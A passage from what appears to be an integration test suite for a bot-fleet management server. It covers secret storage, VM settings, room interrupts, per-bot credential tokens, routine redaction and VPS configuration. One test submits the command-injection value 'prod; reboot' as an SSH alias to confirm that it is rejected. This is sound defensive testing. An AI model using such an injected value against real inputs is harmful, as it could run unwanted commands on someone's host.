      writeFileSync(join(mmxDir, "config.json"), JSON.stringify({ region: "cn" }));
      const chosen = await urlRow();
      expect(chosen.elsewhere).toBe("~/.mmx/config.json");
      expect(chosen.value).toBe("");
      expect(JSON.stringify(chosen)).not.toContain("region");
      // The key row is untouched — that file names no key.
      const keyRow = (await api("GET", "/api/infisical/status")).body.fields
        .find((f: any) => f.id === "minimax.key");
      expect(keyRow.elsewhere).toBeNull();

      // A profile that names the global host is what "blank means global"
      // actually looks like, so it earns no badge at all.
      writeFileSync(join(mmxDir, "config.json"), JSON.stringify({ region: "global" }));
      expect((await urlRow()).elsewhere).toBeNull();
    } finally {
      rmSync(mmxDir, { recursive: true, force: true });
    }
    expect((await urlRow()).elsewhere).toBeNull();
  });

  it("POST /api/infisical/test reports requirement to add machine identity when unconfigured", async () => {
    const res = await api("POST", "/api/infisical/test");
    expect(res.status).toBe(200);
    expect(res.body.ok).toBe(false);
    expect(String(res.body.error)).toMatch(/machine identity|project id/i);
  });

  it("rejects PATCH /api/config combining Infisical settings and credentials", async () => {
    const res = await api("PATCH", "/api/config", {
      infisical: { environment: "staging" },
      xai: { key: "new-xai-key" },
    });
    expect(res.status).toBe(400);
    expect(res.body.error).toMatch(/Updating Infisical settings and credentials in the same request is not supported/);
  });

  it("keeps externally stored Infisical read and write tokens off disk and out of responses", async () => {
    const readToken = "st.fixture-read-token";
    const writeToken = "st.fixture-write-token";
    try {
      const saved = await api("PUT", "/api/config?secretStorage=external", {
        infisical: {
          enabled: false,
          authMethod: "service-token",
          projectId: "11111111-1111-4111-8111-111111111111",
          token: readToken,
          writeToken,
        },
      });
      expect(saved.status).toBe(200);
      expect(saved.body.infisical).toMatchObject({
        enabled: false, authMethod: "service-token", hasToken: true, hasWriteToken: true,
      });
      const disk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(disk.infisical).toMatchObject({ token: "", writeToken: "", credentialStorage: "external" });
      const status = await api("GET", "/api/infisical/status");
      expect(status.status).toBe(200);
      for (const payload of [saved.body, disk, status.body]) {
        expect(JSON.stringify(payload)).not.toContain(readToken);
        expect(JSON.stringify(payload)).not.toContain(writeToken);
      }
      const reloaded = await api("PUT", "/api/config", { profile: { name: "Grace" } });
      expect(reloaded.status).toBe(200);
      expect(reloaded.body.infisical).toMatchObject({ hasToken: true, hasWriteToken: true });
    } finally {
      await api("PUT", "/api/config?secretStorage=external", {
        infisical: { enabled: false, projectId: "", token: "", writeToken: "", authMethod: "service-token" },
      });
    }
  });

  it("allows exact source-based Infisical test and sync despite an encrypted primary credential marker", async () => {
    const projectId = "fixture-source-project";
    const source = { name: "primary-source", projectId, environment: "prod", secretPath: "/", tokenEnv: "BF_SCOPE_FIXTURE_MISSING" };
    try {
      expect((await api("PUT", "/api/config?secretStorage=external", { infisical: {
        enabled: false, authMethod: "machine-identity", projectId, clientId: "fixture-client", clientSecret: "fixture-encrypted-secret",
      } })).status).toBe(200);
      const saved = await api("PATCH", "/api/config", { infisical: {
        enabled: true, authMethod: "service-token", environment: "prod", secretPath: "/", readSources: [source],
      } });
      expect(saved.status).toBe(200);
      const tested = await api("POST", "/api/infisical/test");
      expect(tested.status).toBe(200);
      expect(tested.body.ok).toBe(false);
      expect(tested.body.error).toContain("BF_SCOPE_FIXTURE_MISSING");
      expect((await api("POST", "/api/infisical/sync")).status).toBe(200);
      expect((await api("PATCH", "/api/config", { infisical: { readSources: [{ ...source, secretPath: "/another-folder" }] } })).status).toBe(200);
      expect((await api("POST", "/api/infisical/test")).status).toBe(409);
    } finally {
      await api("PUT", "/api/config?secretStorage=external", { infisical: {
        enabled: false, authMethod: "service-token", projectId: "", clientId: "", clientSecret: "", token: "", writeToken: "", readSources: [],
      } });
    }
  });

  it("retains partial Infisical setup metadata and the explicit off switch across saves", async () => {
    try {
      const saved = await api("PATCH", "/api/config", { infisical: {
        enabled: false, authMethod: "service-token", projectId: "partial-project", siteUrl: "https://vault.example.test", readSources: [],
      } });
      expect(saved.status).toBe(200);
      expect(saved.body.infisical).toMatchObject({ configured: false, enabled: false, enabledSetting: false });
      expect((await api("GET", "/api/infisical/status")).body.infisical).toMatchObject({
        enabledSetting: false, siteUrl: "https://vault.example.test", projectId: "partial-project",
      });
      expect((await api("PATCH", "/api/config", { infisical: { refreshMinutes: 20 } })).body.infisical.enabledSetting).toBe(false);
    } finally {
      await api("PATCH", "/api/config", { infisical: { enabled: false, projectId: "", siteUrl: "", refreshMinutes: 15 } });
    }
  });

  it("rejects extra per-project token references before persisting or exposing credentials", async () => {
    const token = "st.fixture-cap-read";
    try {
      expect((await api("PUT", "/api/config?secretStorage=external", { infisical: {
        enabled: false, authMethod: "service-token", projectId: "cap-project", token,
      } })).status).toBe(200);
      const refused = await api("PATCH", "/api/config", { infisical: { readSources: [{
        name: "extra", projectId: "cap-project", secretPath: "/extra", tokenEnv: "OTHER_READ_REFERENCE",
      }] } });
      expect(refused.status).toBe(400);
      expect(refused.body.error).toMatch(/one read token reference/);
      expect(JSON.stringify(refused.body)).not.toContain(token);
      expect((await api("GET", "/api/infisical/status")).body.infisical.readSources).toEqual([]);
    } finally {
      await api("PUT", "/api/config?secretStorage=external", { infisical: { enabled: false, projectId: "", token: "", readSources: [] } });
    }
  });

  it("keeps shared Local VM mode by default and resolves isolated targets per bot when enabled", async () => {
    const first = (await api("POST", "/api/bots")).body.bot;
    const second = (await api("POST", "/api/bots")).body.bot;
    const before = await api("GET", "/api/config");
    // The Host & CLI Integration booleans ride in the same section: a status
    // that omitted them made the Settings checkboxes snap back after a save.
    expect(before.body.localVm).toEqual({
      mode: "shared",
      maxInstances: 2,
      shareCliCredentials: false,
      shareGpgPrivateKeys: false,
      allowHostTerminal: false,
      allowMacSsh: false,
      macSshAlias: "mac",
    });

    const shared = await api("GET", `/api/bots/${first.id}/local-computer`);
    expect(shared.status).toBe(200);
    expect(shared.body).toMatchObject({ mode: "shared", target_key: "shared" });

    const saved = await api("PATCH", "/api/config", {
      localVm: { mode: "per-bot", maxInstances: 3 },
    });
    expect(saved.status).toBe(200);
    expect(saved.body.localVm).toEqual({
      mode: "per-bot",
      maxInstances: 3,
      shareCliCredentials: false,
      shareGpgPrivateKeys: false,
      allowHostTerminal: false,
      allowMacSsh: false,
      macSshAlias: "mac",
    });

    const [firstStatus, secondStatus] = await Promise.all([
      api("GET", `/api/bots/${first.id}/local-computer`),
      api("GET", `/api/bots/${second.id}/local-computer`),
    ]);
    expect(firstStatus.body).toMatchObject({ mode: "per-bot", max_instances: 3 });
    expect(secondStatus.body).toMatchObject({ mode: "per-bot", max_instances: 3 });
    expect(firstStatus.body.target_key).not.toBe(secondStatus.body.target_key);
    expect(firstStatus.body.container_name).not.toBe(secondStatus.body.container_name);
    expect(firstStatus.body.workspace_path).not.toBe(secondStatus.body.workspace_path);

    const invalid = await api("PATCH", "/api/config", { localVm: { maxInstances: 5 } });
    expect(invalid.status).toBe(400);
    expect(invalid.body.error).toContain("localVm.maxInstances");

    const disk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
    expect(disk.localVm).toEqual({ mode: "per-bot", maxInstances: 3 });
    await api("PATCH", "/api/config", { localVm: { mode: "shared", maxInstances: 2 } });
  });

  it("persists the Host & CLI Integration toggles across a save and a fresh read", async () => {
    // The Settings checkboxes are controlled inputs bound to this response.
    // They used to snap back because the status dropped both flags.
    // Restored in `finally`: both flags are process-global, and a leaked
    // `shareCliCredentials` would let a later VPS test mount real host
    // credentials into a container.
    try {
      const saved = await api("PUT", "/api/config", {
        localVm: { shareCliCredentials: true, shareGpgPrivateKeys: true, allowHostTerminal: true },
      });
      expect(saved.status).toBe(200);
      expect(saved.body.localVm).toMatchObject({
        shareCliCredentials: true,
        shareGpgPrivateKeys: true,
        allowHostTerminal: true,
      });

      const reread = await api("GET", "/api/config");
      expect(reread.body.localVm).toMatchObject({
        shareCliCredentials: true,
        shareGpgPrivateKeys: true,
        allowHostTerminal: true,
      });

      const status = await api("GET", "/api/config");
      expect(status.body.localVm).toMatchObject({ shareGpgPrivateKeys: true });

      // Turning one off must not disturb the other.
      const half = await api("PUT", "/api/config", { localVm: { allowHostTerminal: false } });
      expect(half.body.localVm).toMatchObject({
        shareCliCredentials: true,
        shareGpgPrivateKeys: true,
        allowHostTerminal: false,
      });

      // The in-memory status above is served from the same `cfg` the PUT
      // wrote, so only the file on disk proves the save round trip.
      const disk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(disk.localVm).toMatchObject({
        shareCliCredentials: true,
        shareGpgPrivateKeys: true,
        allowHostTerminal: false,
      });
    } finally {
      await api("PUT", "/api/config", {
        localVm: { shareCliCredentials: false, shareGpgPrivateKeys: false, allowHostTerminal: false },
      });
    }
  });

  it("keeps an active turn alive when only the room timeout changes", async () => {
    const created = await api("POST", "/api/bots", {});
    const botId = created.body.bot.id;
    const room = (await api("POST", "/api/groups", {
      name: "Room timeout capture",
      memberIds: [botId],
    })).body.group;
    const ready = await api("PATCH", `/api/groups/${room.id}/setup`, { action: "skip" });
    expect(ready.status).toBe(200);
    try {
      const selected = await api("PATCH", `/api/bots/${botId}`, {
        modelSelection: { instanceId: "claude", model: "claude-sonnet-5" },
      });
      expect(selected.status).toBe(200);

      rmSync(fakeClaudeDump, { force: true });
      const sent = await api("POST", `/api/groups/${room.id}/messages`, { text: "stay active" });
      expect(sent.status).toBe(202);
      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);

      const before = (await api("GET", "/api/bots")).body;
      expect(before.bots.find((bot: { id: string }) => bot.id === botId)?.busy).toBe(true);
      expect(before.groups.find((group: { id: string }) => group.id === room.id)?.busyBotId).toBe(botId);

      const saved = await api("PUT", "/api/config", { rooms: { turnTimeoutMinutes: 20 } });
      expect(saved.status).toBe(200);

      const after = (await api("GET", "/api/bots")).body;
      expect(after.bots.find((bot: { id: string }) => bot.id === botId)?.busy).toBe(true);
      const activeRoom = after.groups.find((group: { id: string }) => group.id === room.id);
      expect(activeRoom?.busyBotId).toBe(botId);
      expect(activeRoom.messages.some((message: { tool?: { name?: string } }) =>
        message.tool?.name?.includes("provider settings changed"),
      )).toBe(false);
    } finally {
      await api("POST", `/api/groups/${room.id}/interrupt`);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots")).body;
        return {
          botBusy: state.bots.find((bot: { id: string }) => bot.id === botId)?.busy,
          roomBusyBotId: state.groups.find((group: { id: string }) => group.id === room.id)?.busyBotId,
        };
      }, { timeout: 5_000 }).toEqual({ botBusy: false, roomBusyBotId: null });
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${botId}`);
      await api("PUT", "/api/config", { rooms: { turnTimeoutMinutes: 5 } });
    }
  });

  it("tracks and interrupts the whole queued channel turn", async () => {
    const first = (await api("POST", "/api/bots", {})).body.bot;
    const second = (await api("POST", "/api/bots", {})).body.bot;
    const room = (await api("POST", "/api/groups", {
      name: "Queued channel turn",
      memberIds: [first.id, second.id],
      setup: { bulletin: "", defaultResponder: { kind: "everyone" } },
    })).body.group;
    try {
      for (const bot of [first, second]) {
        const selected = await api("PATCH", `/api/bots/${bot.id}`, {
          modelSelection: { instanceId: "claude", model: "claude-sonnet-5" },
        });
        expect(selected.status).toBe(200);
      }

      const sent = await api("POST", `/api/groups/${room.id}/messages`, {
        text: "both bots should answer",
        threadId: room.threadId,
      });
      expect(sent.status).toBe(202);

      // The operation is registered before any awaited provider setup. Polling
      // and structural guards therefore cannot see a false idle window.
      const immediate = (await api("GET", "/api/bots?messages=0")).body;
      expect(immediate.groups.find((group: { id: string }) => group.id === room.id))
        .toMatchObject({ working: true, workingThreadIds: [room.threadId], roomEditsBlocked: true });
      expect((await api("POST", `/api/groups/${room.id}/tasks`, { title: "Too soon" })).status).toBe(409);
      expect((await api("PATCH", `/api/groups/${room.id}`, { memberIds: [first.id] })).status).toBe(409);
      expect((await api("PATCH", `/api/groups/${room.id}`, {
        roomEdit: {
          threadId: room.threadId,
          createdAt: room.createdAt,
          expectedName: room.name,
          name: "Too soon",
        },
      })).status).toBe(409);

      const interrupted = await api("POST", `/api/groups/${room.id}/interrupt`, {
        threadId: room.threadId,
      });
      expect(interrupted.status).toBe(200);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body;
        const currentRoom = state.groups.find((group: { id: string }) => group.id === room.id);
        return {
          working: currentRoom?.working,
          workingThreadIds: currentRoom?.workingThreadIds,
          busyBotId: currentRoom?.busyBotId,
          busyBots: state.bots
            .filter((bot: { id: string; busy: boolean }) =>
              (bot.id === first.id || bot.id === second.id) && bot.busy,
            )
            .map((bot: { id: string }) => bot.id),
        };
      }, { timeout: 5_000 }).toEqual({ working: false, workingThreadIds: [], busyBotId: null, busyBots: [] });

      // Cancellation must be durable for the queued remainder, not merely
      // interrupt whichever responder happened to own the process.
      await new Promise((resolve) => setTimeout(resolve, 250));
      const settled = (await api("GET", "/api/bots?messages=0")).body;
      expect(settled.groups.find((group: { id: string }) => group.id === room.id)?.working).toBe(false);
      expect(settled.bots.filter((bot: { id: string; busy: boolean }) =>
        (bot.id === first.id || bot.id === second.id) && bot.busy,
      )).toHaveLength(0);
    } finally {
      await api("POST", `/api/groups/${room.id}/interrupt`, { threadId: room.threadId });
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${first.id}`);
      await api("DELETE", `/api/bots/${second.id}`);
    }
  });

  it("tracks and cancels a queued channel credential continuation before provider dispatch", async () => {
    const first = (await api("POST", "/api/bots", {})).body.bot;
    const second = (await api("POST", "/api/bots", {})).body.bot;
    const room = (await api("POST", "/api/groups", {
      name: "Credential continuation",
      memberIds: [first.id, second.id],
      setup: { bulletin: "", defaultResponder: { kind: "member", botId: first.id } },
    })).body.group;
    try {
      for (const bot of [first, second]) {
        const selected = await api("PATCH", `/api/bots/${bot.id}`, {
          modelSelection: { instanceId: "claude", model: "claude-sonnet-5" },
        });
        expect(selected.status).toBe(200);
      }

      // The comms token is minted per turn and bound to the bot it was
      // issued for, so the peer asking for a credential has to present its
      // OWN token now — a request made under the lead's token, claiming the
      // peer, is refused.  Run the peer's turn first to collect that token,
      // then start the room turn whose hanging provider the continuation
      // has to queue behind.
      rmSync(fakeClaudeDump, { force: true });
      expect((await api("POST", `/api/bots/${second.id}/messages`, { text: "start the peer" })).status).toBe(202);
      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);
      // SAFETY: `fakeClaudeDump` is the mcp.json this test's own fake CLI
      // driver writes on start-up, so its shape is fixed by that writer — the
      // harness only ever copies the file to the bot's home unchanged.
      const peerDump = JSON.parse(readFileSync(fakeClaudeDump, "utf8")) as {
        mcpConfig: { mcpServers: { agents: { env: { OMB_COMMS_TOKEN: string; OMB_BOT_ID: string } } } };
      };
      const token = peerDump.mcpConfig.mcpServers.agents.env.OMB_COMMS_TOKEN;
      expect(token).toMatch(/^[a-f0-9]{48}$/);
      expect(peerDump.mcpConfig.mcpServers.agents.env.OMB_BOT_ID).toBe(second.id);
      await api("POST", `/api/bots/${second.id}/interrupt`, {});
      await expect.poll(async () =>
        (await api("GET", "/api/bots?messages=0")).body.bots.find((bot: { id: string }) => bot.id === second.id)
          ?.busy, { timeout: 10_000 }).toBe(false);

      rmSync(fakeClaudeDump, { force: true });
      expect((await api("POST", `/api/groups/${room.id}/messages`, { text: "start the lead" })).status).toBe(202);
      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);
      // SAFETY: `fakeClaudeDump` is the mcp.json this test's own fake CLI
      // driver writes on start-up, so its shape is fixed by that writer — the
      // harness only ever copies the file to the bot's home unchanged.
      const firstDump = JSON.parse(readFileSync(fakeClaudeDump, "utf8")) as {
        pid: number;
        mcpConfig: { mcpServers: { agents: { env: { OMB_COMMS_TOKEN: string; OMB_BOT_ID: string } } } };
      };
      // the lead's own token is a different one, bound to the lead
      expect(firstDump.mcpConfig.mcpServers.agents.env.OMB_BOT_ID).toBe(first.id);
      expect(firstDump.mcpConfig.mcpServers.agents.env.OMB_COMMS_TOKEN).not.toBe(token);
      const callerId = second.id;

      const requested = await fetch(`${BASE}/api/internal/request-credential`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${token}`,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          fromBotId: callerId,
          fromThreadId: room.threadId,
          credentialId: "openaiImageApiKey",
          reason: "needed for the queued task",
        }),
      });
      expect(requested.status).toBe(201);
      const { messageId } = (await requested.json()) as { messageId: string };

      const resumed = await api("POST", `/api/bots/${second.id}/secret-cards/${messageId}/dismiss`, {
        threadId: room.threadId,
      });
      expect(resumed).toEqual({ status: 200, body: { dismissed: true, resumed: true } });

      const queued = (await api("GET", "/api/bots?messages=0")).body;
      expect(queued.groups.find((group: { id: string }) => group.id === room.id)?.working).toBe(true);
      const deletion = await api("DELETE", `/api/groups/${room.id}`);
      expect(deletion.status).toBe(409);
      expect(deletion.body.error).toMatch(/working/i);

      expect((await api("POST", `/api/groups/${room.id}/interrupt`, { threadId: room.threadId })).status).toBe(200);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body;
        return {
          working: state.groups.find((group: { id: string }) => group.id === room.id)?.working,
          secondBusy: Boolean(state.bots.find((bot: { id: string }) => bot.id === second.id)?.busy),
        };
      }, { timeout: 5_000 }).toEqual({ working: false, secondBusy: false });

      // The continuation sat behind the lead's hanging provider. Interrupting
      // the room must cancel it before a second provider process is spawned.
      await new Promise((resolve) => setTimeout(resolve, 250));
      expect(JSON.parse(readFileSync(fakeClaudeDump, "utf8")).pid).toBe(firstDump.pid);
    } finally {
      await api("POST", `/api/groups/${room.id}/interrupt`, { threadId: room.threadId });
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body;
        return state.groups.find((group: { id: string }) => group.id === room.id)?.working;
      }, { timeout: 5_000 }).toBe(false);
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${first.id}`);
      await api("DELETE", `/api/bots/${second.id}`);
    }
  });

  it("keeps chat-created routines inert until their durable card is confirmed", async () => {
    const bot = (await api("POST", "/api/bots", {})).body.bot;
    let routineId = "";
    let legacyRoutineId = "";
    const bulkRoutineIds: string[] = [];
    try {
      const selected = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-sonnet-5" },
      });
      expect(selected.status).toBe(200);

      rmSync(fakeClaudeDump, { force: true });
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "prepare a routine" })).status).toBe(202);
      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);
      const dump = JSON.parse(readFileSync(fakeClaudeDump, "utf8"));
      const token = dump.mcpConfig.mcpServers.agents.env.OMB_COMMS_TOKEN;
      expect(token).toMatch(/^[a-f0-9]{48}$/);
      const internalHeaders = {
        authorization: `Bearer ${token}`,
        "content-type": "application/json",
      };

      const before = await fetch(
        `${BASE}/api/internal/routines?fromBotId=${encodeURIComponent(bot.id)}&fromThreadId=${encodeURIComponent(bot.threadId)}`,
        { headers: internalHeaders },
      );
      expect(before.status).toBe(200);
      expect(z.object({ routines: z.array(z.unknown()) }).parse(await before.json()).routines).toEqual([]);

      const unavailableCloud = await fetch(`${BASE}/api/internal/routine-requests`, {
        method: "POST",
        headers: internalHeaders,
        body: JSON.stringify({
          fromBotId: bot.id,
          fromThreadId: bot.threadId,
          action: "create",
          routine: {
            name: "Cloud brief",
            instructions: "Summarize today's priorities in the Cloud VM.",
            schedule: { type: "weekly", time: "09:00", weekdays: ["monday"] },
            runOn: "cloud",
          },
        }),
      });
      expect(unavailableCloud.status).toBe(409);
      expect(await unavailableCloud.json()).toMatchObject({
        error: expect.stringMatching(/Box API key|Cloud VM runner/i),
      });

      const proposed = await fetch(`${BASE}/api/internal/routine-requests`, {
        method: "POST",
        headers: internalHeaders,
        body: JSON.stringify({
          fromBotId: bot.id,
          fromThreadId: bot.threadId,
          action: "create",
          routine: {
            name: "Weekday brief",
            instructions: "Summarize the priorities for today.",
            schedule: {
              type: "weekly",
              time: "09:00",
              weekdays: ["monday", "tuesday", "wednesday", "thursday", "friday"],
            },
            runOn: "bot",
            durationMinutes: 30,
          },
        }),
      });
      expect(proposed.status).toBe(201);
      const proposal = z.object({ requestId: z.string() }).passthrough().parse(await proposed.json());

      const stillInert = await api("GET", "/api/routines");
      expect(stillInert.body.routines.filter((routine: { botId: string }) => routine.botId === bot.id)).toEqual([]);
      const state = (await api("GET", "/api/bots")).body;
      const card = state.bots
        .find((candidate: { id: string }) => candidate.id === bot.id)
        ?.messages.find((message: { card?: { requestId?: string } }) => message.card?.requestId === proposal.requestId);
      expect(card?.card).toMatchObject({
        tool: "schedule_routine",
        routineRequest: { botId: bot.id, threadId: bot.threadId },
      });
      expect(card?.card.answered).toBeUndefined();

      const scopedURL = `/api/threads/${bot.threadId}/respond?expectedQuestionId=${encodeURIComponent(card.id)}`;
      expect((await api("POST", scopedURL, {
        requestId: proposal.requestId,
        behavior: "answer",
        message: "Blue",
      })).status).toBe(409);
      expect((await api("GET", "/api/routines")).body.routines
        .filter((routine: { botId: string }) => routine.botId === bot.id)).toEqual([]);

      const confirmed = await api("POST", `/api/threads/${bot.threadId}/respond`, {
        requestId: proposal.requestId,
        behavior: "allow",
      });
      expect(confirmed).toMatchObject({ status: 200, body: { outcome: "allowed-once", routineAction: "create" } });
      routineId = confirmed.body.resultId;
      await expect.poll(async () => {
        const decisions = (await api("GET", "/api/decisions")).body.decisions;
        return decisions
          .filter((decision: { requestId?: string }) => decision.requestId === proposal.requestId)
          .map((decision: { decision: string; source: string }) => `${decision.decision}:${decision.source}`)
          .sort();
      }).toEqual(["card-shown:routine", "user-approved:user"]);

      const after = await api("GET", "/api/routines");
      expect(after.body.timeZone).toBe(CHILD_TIME_ZONE);
      expect(after.body.routines.filter((routine: { botId: string }) => routine.botId === bot.id)).toHaveLength(1);
      const duplicate = await api("POST", `/api/threads/${bot.threadId}/respond`, {
        requestId: proposal.requestId,
        behavior: "allow",
      });
      expect(duplicate.body.alreadySettled).toBe(true);
      expect((await api("GET", "/api/routines")).body.routines
        .filter((routine: { botId: string }) => routine.botId === bot.id)).toHaveLength(1);

      // Calendar-created routines may predate chat-card redaction. Listing
      // them to a model must redact the whole prompt before returning its
      // bounded preview, and tell the model when that preview is incomplete.
      const fakeSecret = `Bearer ${"a".repeat(24)}`;
      const fakeNameSecret = `sk-proj-${"b".repeat(24)}`;
      const legacy = await api("POST", "/api/routines", {
        name: `Legacy ${fakeNameSecret}`,
        prompt: `${fakeSecret}\n${"Review the archive. ".repeat(180)}`,
        botId: bot.id,
        runOn: "bot",
        enabled: false,
        schedule: { type: "daily", time: "10:00", weekdays: [1] },
      });
      legacyRoutineId = legacy.body.routine.id;
      // Exercise the maximum list size with maximum-size instructions without
      // logging or snapshotting any instruction text.
      for (let index = 0; index < 98; index += 1) {
        const bulk = await api("POST", "/api/routines", {
          name: `Budget probe ${index}`,
          prompt: "x".repeat(2_000),
          botId: bot.id,
          runOn: "bot",
          enabled: false,
          schedule: { type: "daily", time: "10:00", weekdays: [1] },
        });
        bulkRoutineIds.push(bulk.body.routine.id);
      }
      expect(legacy.body.routine.schedule.timeZone).toBe(CHILD_TIME_ZONE);
      const listed = await fetch(
        `${BASE}/api/internal/routines?fromBotId=${encodeURIComponent(bot.id)}&fromThreadId=${encodeURIComponent(bot.threadId)}`,
        { headers: internalHeaders },
      );
      expect(listed.status).toBe(200);
      const listedBody = z.object({
        routines: z.array(z.object({
          id: z.string(),
          instructionsPreview: z.string(),
          instructionsPreviewTruncated: z.boolean(),
          schedule: z.object({ timeZone: z.string().optional() }).passthrough(),
        }).passthrough()),
      }).parse(await listed.json());
      expect(listedBody.routines).toHaveLength(100);
      expect(Buffer.byteLength(JSON.stringify(listedBody))).toBeLessThan(50_000);
      const legacyResult = listedBody.routines.find((routine) => routine.id === legacyRoutineId)!;
      expect(legacyResult.schedule.timeZone).toBeUndefined();
      expect(legacyResult.instructionsPreview).not.toContain(fakeSecret);
      expect(legacyResult.name).not.toContain(fakeNameSecret);
      expect(legacyResult.instructionsPreview).toContain("redacted");
      expect(legacyResult.instructionsPreviewTruncated).toBe(true);

      const detail = await fetch(
        `${BASE}/api/internal/routines?fromBotId=${encodeURIComponent(bot.id)}&fromThreadId=${encodeURIComponent(bot.threadId)}&routineId=${encodeURIComponent(legacyRoutineId)}`,
        { headers: internalHeaders },
      );
      expect(detail.status).toBe(200);
      const detailBody = z.object({ routine: z.object({ id: z.string(), instructions: z.string() }) }).passthrough().parse(await detail.json());
      expect(detailBody.routine.id).toBe(legacyRoutineId);
      expect(detailBody.routine.instructions.length).toBeGreaterThan(2_000);
      expect(detailBody.routine.instructions).not.toContain(fakeSecret);
      expect(detailBody.routine.instructions).toContain("redacted");
      const hiddenDetail = await fetch(
        `${BASE}/api/internal/routines?fromBotId=${encodeURIComponent(bot.id)}&fromThreadId=${encodeURIComponent(bot.threadId)}&routineId=not-owned-by-this-bot`,
        { headers: internalHeaders },
      );
      expect(hiddenDetail.status).toBe(404);
      const wrongDetailThread = await fetch(
        `${BASE}/api/internal/routines?fromBotId=${encodeURIComponent(bot.id)}&fromThreadId=not-this-bots-thread&routineId=${encodeURIComponent(legacyRoutineId)}`,
        { headers: internalHeaders },
      );
      expect(wrongDetailThread.status).toBe(403);

      // Echoing the bot-facing listing into a normal time edit must not turn
      // its display-only harness zone into a stored recurrence zone.
      const legacyEdit = await fetch(`${BASE}/api/internal/routine-requests`, {
        method: "POST",
        headers: internalHeaders,
        body: JSON.stringify({
          fromBotId: bot.id,
          fromThreadId: bot.threadId,
          action: "update",
          routineId: legacyRoutineId,
          changes: { schedule: { ...legacyResult.schedule, time: "10:30" } },
        }),
      });
      expect(legacyEdit.status).toBe(201);
      const legacyProposal = z.object({ requestId: z.string() }).parse(await legacyEdit.json());
      expect((await api("POST", `/api/threads/${bot.threadId}/respond`, {
        requestId: legacyProposal.requestId,
        behavior: "allow",
      })).status).toBe(200);
      const editedLegacy = (await api("GET", "/api/routines")).body.routines.find(
        (routine: { id: string }) => routine.id === legacyRoutineId,
      );
      expect(editedLegacy.schedule).toMatchObject({ time: "10:30" });
      expect(editedLegacy.scheduleTimeZoneSource).toBe("host");

      // The public representation is itself safe to round-trip.  A generic
      // client can PATCH its copied routine without persisting the effective
      // display zone as a new explicit recurrence zone.
      const echoedLegacy = await api("PATCH", `/api/routines/${legacyRoutineId}`, {
        ...editedLegacy,
        schedule: { ...editedLegacy.schedule, time: "10:45" },
      });
      expect(echoedLegacy.status).toBe(200);
      expect(echoedLegacy.body.routine.schedule).toMatchObject({ time: "10:45" });
      expect(echoedLegacy.body.routine.scheduleTimeZoneSource).toBe("host");

      const wrongThread = await fetch(`${BASE}/api/internal/routine-requests`, {
        method: "POST",
        headers: internalHeaders,
        body: JSON.stringify({
          fromBotId: bot.id,
          fromThreadId: "not-this-bots-thread",
          action: "pause",
          routineId,
        }),
      });
      expect(wrongThread.status).toBe(403);
    } finally {
      for (const bulkRoutineId of bulkRoutineIds) await api("DELETE", `/api/routines/${bulkRoutineId}`);
      if (legacyRoutineId) await api("DELETE", `/api/routines/${legacyRoutineId}`);
      if (routineId) await api("DELETE", `/api/routines/${routineId}`);
      await api("POST", `/api/bots/${bot.id}/interrupt`);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, 60_000);

  it("validates the non-secret VPS alias and keeps old bots on Box by default", async () => {
    const before = await api("GET", "/api/bots");
    const bot = before.body.bots[0];
    expect(bot.cloudBackend).toBeUndefined();

    const bad = await api("PUT", "/api/config", { vps: { sshAlias: "prod; reboot" } });
    expect(bad.status).toBe(400);

    const saved = await api("PUT", "/api/config", { vps: { sshAlias: "production-vps" } });
    expect(saved.status).toBe(200);
    // The per-desktop budget is always resolved in the response, so the client
    // can show what a new desktop will actually get rather than whether
    // someone happened to set it.
    expect(saved.body.vps).toEqual({
      configured: true,
      sshAlias: "production-vps",
      memoryGib: VPS_DEFAULT_MEMORY_GIB,
      cpus: VPS_DEFAULT_CPUS,
    });
    expect(JSON.stringify(saved.body)).not.toContain("privateKey");

    const patched = await api("PATCH", `/api/bots/${bot.id}`, { cloudBackend: "vps" });
    expect(patched.status).toBe(200);
    expect(patched.body.bot.cloudBackend).toBe("vps");
    const autoStart = await api("PATCH", `/api/bots/${bot.id}`, { autoStartVps: true });
    expect(autoStart.status).toBe(200);
    expect(autoStart.body.bot.autoStartVps).toBe(true);
    expect((await api("PATCH", `/api/bots/${bot.id}`, { autoStartVps: "yes" })).status).toBe(400);
    const invalid = await api("PATCH", `/api/bots/${bot.id}`, { cloudBackend: "daytona" });
    expect(invalid.status).toBe(400);
  });

  it("sends the backend a bot really uses without disturbing the raw value", async () => {
    // The workspace default fills in for a bot that was never pinned, and the
    // join route resolves it that way.  A phone deciding whether to offer the
    // live cloud desktop must see that answer, while the desktop keeps the
    // stored value to tell an inherited backend from a pinned one.
    const originalDefault = (await api("GET", "/api/config")).body.botDefaults.cloudBackend ?? "box";
    const unpinned = (await api("POST", "/api/bots", { name: "Unpinned Backend" })).body.bot;
    const pinned = (await api("POST", "/api/bots", { name: "Pinned Backend" })).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${pinned.id}`, { cloudBackend: "box" })).status).toBe(200);
      const find = async (id: string) =>
        (await api("GET", "/api/bots")).body.bots.find((candidate: { id: string }) => candidate.id === id);

      expect((await api("PUT", "/api/config", { botDefaults: { cloudBackend: "box" } })).status).toBe(200);
      let unpinnedWire = await find(unpinned.id);
      expect(unpinnedWire.cloudBackend).toBeUndefined();
